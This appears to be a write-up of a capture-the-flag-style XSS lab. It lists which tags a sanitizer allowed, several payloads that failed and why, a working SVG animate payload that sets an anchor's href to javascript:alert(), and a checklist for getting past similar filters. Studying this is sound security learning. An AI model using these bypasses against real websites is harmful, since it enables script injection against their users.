---
type: archive
title: "XSS filter notes from the href lab"
category: Payloads
date: 2026-12-09
files: "tags_allowed.txt, tags_blocked.txt, events_results.txt, payloads.md"
summary: "The tag allowlist the lab filter used, the payloads that failed and why, and the one that worked. Written down so the next filter starts from a checklist."
---

## Tags the filter allowed
Out of 178 tags tested, 11 passed. Everything else returned "Tag is not allowed".

| Tag | Notes |
|---|---|
| `a` | Allowed, but `href` and event handlers on it are blocked |
| `animate` | SVG animation element, the way through |
| `svg` | Parent for the other SVG tags |
| `text` | Visible label inside SVG, clickable |
| `circle`, `ellipse`, `line`, `rect`, `image` | SVG shapes |
| `discard`, `title` | Allowed, not useful here |

Blocked and tested by hand: `b`, `input`, `form`, `button`.

## Events
118 event names were tested against the allowed tags. None passed. The lab description already said so.

## Payloads that failed
| Payload | Why it failed |
|---|---|
| `<b>xss</b>` | `b` is not on the allowlist |
| `<a onclick="alert(1)">` | Event handlers are blocked |
| `<button type="submit" value=alert()>` | `button` is blocked and `value` is only data |
| `<svg><a hey="javascript:alert()"><animate attributeName=hey to=href>` | `attributeName` and `to` swapped |
| `...values=javascript:alert()/>` | No space before `/>`, so `/` joined the unquoted value |

## Payload that worked
```
<svg><a><animate attributeName=href values=javascript:alert() /><text x=20 y=20>Click</text></a>
```

## Checklist for the next filter
1. Read the description. It lists what is blocked.
2. Enumerate tags first, because the tag list decides everything else.
3. Test one character class at a time and read the raw source.
4. Look for ways to build a blocked name at runtime: SVG `animate` or `set`, DOM sinks.
5. Check spacing around unquoted attributes when a payload "looks right" and fails.
6. Confirm in a real browser, not by reading the response.

See [the writeup](#/entry/reflected-xss-event-handlers-href-blocked) for the full steps.
